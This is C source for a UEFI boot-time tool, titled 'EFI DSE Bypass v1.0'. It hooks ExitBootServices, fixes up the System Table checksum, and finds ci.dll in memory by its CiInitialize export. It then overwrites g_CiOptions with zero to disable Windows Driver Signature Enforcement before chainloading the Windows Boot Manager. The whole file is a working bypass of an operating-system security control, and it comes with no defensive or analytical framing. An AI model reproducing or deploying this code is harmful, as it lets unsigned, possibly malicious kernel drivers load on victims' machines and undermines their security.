#define GNU_EFI_USE_MS_ABI 1
#include <efi.h>
#include <efilib.h>
#include "pe.h"

static EFI_EXIT_BOOT_SERVICES OrigExitBootServices;
static EFI_HANDLE gImageHandle;
static BOOLEAN gPatched = FALSE;
static UINT8 gPatchMethod = 0;

static int AsciiStrCmpN(const char *a, const char *b, UINTN n)
{
    for (UINTN i = 0; i < n; i++) {
        if (a[i] != b[i]) return (int)a[i] - (int)b[i];
        if (a[i] == 0) return 0;
    }
    return 0;
}

static UINTN AsciiStrLen(const char *s)
{
    UINTN n = 0;
    while (s[n]) n++;
    return n;
}

static BOOLEAN IsMZ(UINT8 *base, UINTN regionSize)
{
    if (regionSize < 4096) return FALSE;
    if (base[0] != 'M' || base[1] != 'Z') return FALSE;
    PE_DOS_HDR *dos = (PE_DOS_HDR *)base;
    if (dos->e_lfanew == 0 || dos->e_lfanew > regionSize - sizeof(PE_NT_HDRS64))
        return FALSE;
    PE_NT_HDRS64 *nt = (PE_NT_HDRS64 *)(base + dos->e_lfanew);
    if (nt->Signature != PE_NT_MAGIC) return FALSE;
    if (nt->OptionalHeader.Magic != PE_OPT64_MAGIC) return FALSE;
    return TRUE;
}

static PE_NT_HDRS64 *GetNtHeaders(UINT8 *base)
{
    PE_DOS_HDR *dos = (PE_DOS_HDR *)base;
    return (PE_NT_HDRS64 *)(base + dos->e_lfanew);
}

static BOOLEAN HasExportName(UINT8 *base, UINTN imgSize, const char *name)
{
    PE_NT_HDRS64 *nt = GetNtHeaders(base);
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_EXPORT)
        return FALSE;

    PE_DATA_DIR *expDir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (expDir->VirtualAddress == 0 || expDir->Size == 0)
        return FALSE;
    if (expDir->VirtualAddress + expDir->Size > imgSize)
        return FALSE;

    PE_EXPORT_DIR *exp = (PE_EXPORT_DIR *)(base + expDir->VirtualAddress);
    if (exp->AddressOfNames == 0 || exp->NumberOfNames == 0)
        return FALSE;
    if (exp->AddressOfNames > imgSize)
        return FALSE;

    UINT32 *names = (UINT32 *)(base + exp->AddressOfNames);
    UINTN nameLen = AsciiStrLen(name);

    for (UINT32 i = 0; i < exp->NumberOfNames && i < 4096; i++) {
        if (names[i] == 0 || names[i] >= imgSize)
            continue;
        char *expName = (char *)(base + names[i]);
        if (AsciiStrCmpN(expName, name, nameLen + 1) == 0)
            return TRUE;
    }
    return FALSE;
}

static UINT32 GetExportRva(UINT8 *base, UINTN imgSize, const char *name)
{
    PE_NT_HDRS64 *nt = GetNtHeaders(base);
    PE_DATA_DIR *expDir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PE_EXPORT_DIR *exp = (PE_EXPORT_DIR *)(base + expDir->VirtualAddress);

    UINT32 *names = (UINT32 *)(base + exp->AddressOfNames);
    UINT16 *ordinals = (UINT16 *)(base + exp->AddressOfNameOrdinals);
    UINT32 *funcs = (UINT32 *)(base + exp->AddressOfFunctions);
    UINTN nameLen = AsciiStrLen(name);

    for (UINT32 i = 0; i < exp->NumberOfNames && i < 4096; i++) {
        if (names[i] == 0 || names[i] >= imgSize)
            continue;
        char *expName = (char *)(base + names[i]);
        if (AsciiStrCmpN(expName, name, nameLen + 1) == 0) {
            UINT16 ord = ordinals[i];
            if (ord < exp->NumberOfFunctions)
                return funcs[ord];
        }
    }
    return 0;
}

/*
 * Patch g_CiOptions in ci.dll.
 *
 * Strategy: find CiInitialize export, scan forward for the instruction
 * that writes to g_CiOptions. Common patterns:
 *   mov [rip+disp32], ecx  -> 89 0D xx xx xx xx
 *   mov [rip+disp32], eax  -> 89 05 xx xx xx xx
 *
 * g_CiOptions is typically written within the first ~512 bytes of
 * CiInitialize on Windows 10 1903+ and Windows 11.
 */
static BOOLEAN PatchCiOptions(UINT8 *ciBase, UINTN ciSize)
{
    UINT32 ciInitRva = GetExportRva(ciBase, ciSize, "CiInitialize");
    if (ciInitRva == 0 || ciInitRva >= ciSize)
        return FALSE;

    UINT8 *ciInit = ciBase + ciInitRva;
    UINTN scanLen = 512;
    if (ciInitRva + scanLen > ciSize)
        scanLen = ciSize - ciInitRva;

    for (UINTN i = 0; i + 6 <= scanLen; i++) {
        // mov [rip+disp32], ecx (89 0D) or mov [rip+disp32], eax (89 05)
        if (ciInit[i] == 0x89 && (ciInit[i+1] == 0x0D || ciInit[i+1] == 0x05)) {
            INT32 disp = *(INT32 *)(ciInit + i + 2);
            UINT8 *target = ciInit + i + 6 + disp;

            if (target >= ciBase && target + 4 <= ciBase + ciSize) {
                UINT32 *pCiOptions = (UINT32 *)target;
                *pCiOptions = 0;
                gPatchMethod = 1;
                return TRUE;
            }
        }
    }

    // Fallback: scan wider area (first 2048 bytes)
    scanLen = 2048;
    if (ciInitRva + scanLen > ciSize)
        scanLen = ciSize - ciInitRva;

    for (UINTN i = 0; i + 6 <= scanLen; i++) {
        if (ciInit[i] == 0x89 && (ciInit[i+1] == 0x0D || ciInit[i+1] == 0x05)) {
            INT32 disp = *(INT32 *)(ciInit + i + 2);
            UINT8 *target = ciInit + i + 6 + disp;

            if (target >= ciBase && target + 4 <= ciBase + ciSize) {
                UINT32 *pCiOptions = (UINT32 *)target;
                *pCiOptions = 0;
                gPatchMethod = 2;
                return TRUE;
            }
        }
    }

    return FALSE;
}

static void ScanAndPatch(void)
{
    UINTN mapSize = 0, mapKey, descSize;
    UINT32 descVer;
    EFI_MEMORY_DESCRIPTOR *memMap = NULL;

    // First call to get required size
    EFI_STATUS st = BS->GetMemoryMap(&mapSize, NULL, &mapKey, &descSize, &descVer);
    if (st != EFI_BUFFER_TOO_SMALL)
        return;

    mapSize += 8 * descSize;
    st = BS->AllocatePool(EfiLoaderData, mapSize, (VOID **)&memMap);
    if (EFI_ERROR(st) || !memMap)
        return;

    st = BS->GetMemoryMap(&mapSize, memMap, &mapKey, &descSize, &descVer);
    if (EFI_ERROR(st))
        return;

    UINTN numEntries = mapSize / descSize;
    for (UINTN i = 0; i < numEntries; i++) {
        EFI_MEMORY_DESCRIPTOR *desc = (EFI_MEMORY_DESCRIPTOR *)((UINT8 *)memMap + i * descSize);

        // Windows kernel images are loaded as EfiLoaderData or EfiLoaderCode
        if (desc->Type != EfiLoaderData && desc->Type != EfiLoaderCode &&
            desc->Type != EfiBootServicesData && desc->Type != EfiBootServicesCode)
            continue;

        UINT8 *base = (UINT8 *)(UINTN)desc->PhysicalStart;
        UINTN regionSize = desc->NumberOfPages * 4096;

        if (!IsMZ(base, regionSize))
            continue;

        PE_NT_HDRS64 *nt = GetNtHeaders(base);
        UINTN imgSize = nt->OptionalHeader.SizeOfImage;
        if (imgSize > regionSize)
            imgSize = regionSize;

        // Check if this PE exports "CiInitialize" — that's ci.dll
        if (!HasExportName(base, imgSize, "CiInitialize"))
            continue;

        if (PatchCiOptions(base, imgSize)) {
            gPatched = TRUE;
            return;
        }
    }
}

static EFI_STATUS EFIAPI HookedExitBootServices(
    EFI_HANDLE ImageHandle,
    UINTN MapKey)
{
    // Restore original pointer so Windows can call it normally on retry
    BS->ExitBootServices = OrigExitBootServices;

    if (!gPatched) {
        ScanAndPatch();
    }

    return OrigExitBootServices(ImageHandle, MapKey);
}

EFI_STATUS efi_main(EFI_HANDLE ImageHandle, EFI_SYSTEM_TABLE *SystemTable)
{
    InitializeLib(ImageHandle, SystemTable);
    gImageHandle = ImageHandle;

    ST->ConOut->ClearScreen(ST->ConOut);
    ST->ConOut->SetAttribute(ST->ConOut, EFI_WHITE | EFI_BACKGROUND_BLACK);

    Print(L"\n");
    Print(L"  ========================================\n");
    Print(L"       EFI DSE Bypass v1.0\n");
    Print(L"       Secure Boot + Driver Loading\n");
    Print(L"  ========================================\n\n");

    // Hook ExitBootServices
    OrigExitBootServices = BS->ExitBootServices;
    BS->ExitBootServices = HookedExitBootServices;
    Print(L"[OK] ExitBootServices hooked\n");

    // Fix System Table CRC32 after modifying BS
    SystemTable->Hdr.CRC32 = 0;
    UINT32 crc = 0;
    BS->CalculateCrc32((VOID *)SystemTable, SystemTable->Hdr.HeaderSize, &crc);
    SystemTable->Hdr.CRC32 = crc;
    Print(L"[OK] System Table CRC32 fixed\n");

    // Find and chainload Windows Boot Manager
    Print(L"[..] Searching for Windows Boot Manager...\n");

    CHAR16 *bootPaths[] = {
        L"\\EFI\\Microsoft\\Boot\\bootmgfw.efi",
        L"\\EFI\\Boot\\Microsoft\\Boot\\bootmgfw.efi",
        NULL
    };

    EFI_HANDLE *handles = NULL;
    UINTN handleCount = 0;
    EFI_GUID sfspGuid = EFI_SIMPLE_FILE_SYSTEM_PROTOCOL_GUID;

    BS->LocateHandleBuffer(ByProtocol, &sfspGuid, NULL, &handleCount, &handles);

    for (UINTN i = 0; i < handleCount; i++) {
        EFI_SIMPLE_FILE_SYSTEM_PROTOCOL *fs = NULL;
        BS->HandleProtocol(handles[i], &sfspGuid, (VOID **)&fs);
        if (!fs) continue;

        EFI_FILE_HANDLE root = NULL;
        fs->OpenVolume(fs, &root);
        if (!root) continue;

        for (int p = 0; bootPaths[p]; p++) {
            EFI_FILE_HANDLE file = NULL;
            if (!EFI_ERROR(root->Open(root, &file, bootPaths[p], EFI_FILE_MODE_READ, 0))) {
                file->Close(file);
                root->Close(root);

                Print(L"[OK] Found: %s\n", bootPaths[p]);
                Print(L"[..] Loading Windows Boot Manager...\n");

                EFI_DEVICE_PATH *devPath = FileDevicePath(handles[i], bootPaths[p]);
                if (devPath) {
                    EFI_HANDLE imgHandle = NULL;
                    EFI_STATUS st = BS->LoadImage(TRUE, ImageHandle, devPath, NULL, 0, &imgHandle);
                    if (!EFI_ERROR(st)) {
                        Print(L"[OK] Loaded. Starting boot (DSE will be patched)...\n\n");
                        BS->FreePool(devPath);
                        if (handles) BS->FreePool(handles);
                        return BS->StartImage(imgHandle, NULL, NULL);
                    }
                    Print(L"[!!] LoadImage failed: %r\n", st);
                    BS->FreePool(devPath);
                }
                goto done;
            }
        }
        root->Close(root);
    }

done:
    if (handles) BS->FreePool(handles);
    Print(L"[!!] Windows Boot Manager not found\n");
    Print(L"[!!] Type 'exit' to return to firmware\n");
    return EFI_NOT_FOUND;
}
